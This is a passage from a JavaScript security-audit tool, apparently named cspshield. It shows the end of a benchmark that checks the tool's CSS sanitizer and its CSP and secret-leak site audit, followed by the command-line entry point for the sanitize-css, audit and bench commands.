  // Steady-state passes over the large adversarial stylesheet.
  for (let k = 0; k < 2; k++) sanitizeCss(bigCss);

  const siteDir = fs.mkdtempSync(path.join(os.tmpdir(), "cspshield-bench-"));
  let audit;
  try {
    buildBenchSite(siteDir);
    audit = auditSite(siteDir);
    if (JSON.stringify(audit.csp_issues) !== JSON.stringify(["missing_base_uri", "missing_object_none"])) {
      throw new Error(`bench: unexpected csp_issues ${JSON.stringify(audit.csp_issues)}`);
    }
    if (audit.secret_findings.length !== 6) {
      throw new Error(`bench: expected 6 secret findings, got ${audit.secret_findings.length}`);
    }
    audit = auditSite(siteDir); // second pass must be stable
  } finally {
    fs.rmSync(siteDir, { recursive: true, force: true });
  }

  const seconds = (performance.now() - t0) / 1000;
  return {
    ok: true,
    seconds: Number(seconds.toFixed(4)),
    max_rss: process.memoryUsage().rss,
    css_len: first.css.length,
    css_dropped_rules: first.dropped_rules,
    css_dropped_decls: first.dropped_decls,
    files_scanned: audit.files_scanned,
    csp_issues: audit.csp_issues,
    secret_findings: audit.secret_findings.length,
  };
}

/* ================================ CLI ==================================== */

function main() {
  const [cmd, arg] = process.argv.slice(2);
  if (cmd === "sanitize-css") {
    const raw = fs.readFileSync(arg, "utf8");
    const first = sanitizeCss(raw);
    const second = sanitizeCss(first.css);
    console.log(JSON.stringify({ ...first, idempotent: second.css === first.css }));
    if (second.css !== first.css) process.exitCode = 1;
  } else if (cmd === "audit") {
    console.log(JSON.stringify(auditSite(arg)));
  } else if (cmd === "bench") {
    console.log(JSON.stringify(runBench()));
  } else {
    console.error("usage: cspshield.mjs <sanitize-css <in.css>|audit <site_dir>|bench>");
    process.exit(2);
  }
}

const invokedPath = process.argv[1] ? path.resolve(process.argv[1]) : "";
if (invokedPath && invokedPath === path.resolve(fileURLToPath(import.meta.url))) {
  try {
    main();
  } catch (err) {
    console.log(JSON.stringify({ ok: false, error: err && err.message ? err.message : String(err) }));
    process.exit(1);
  }
}

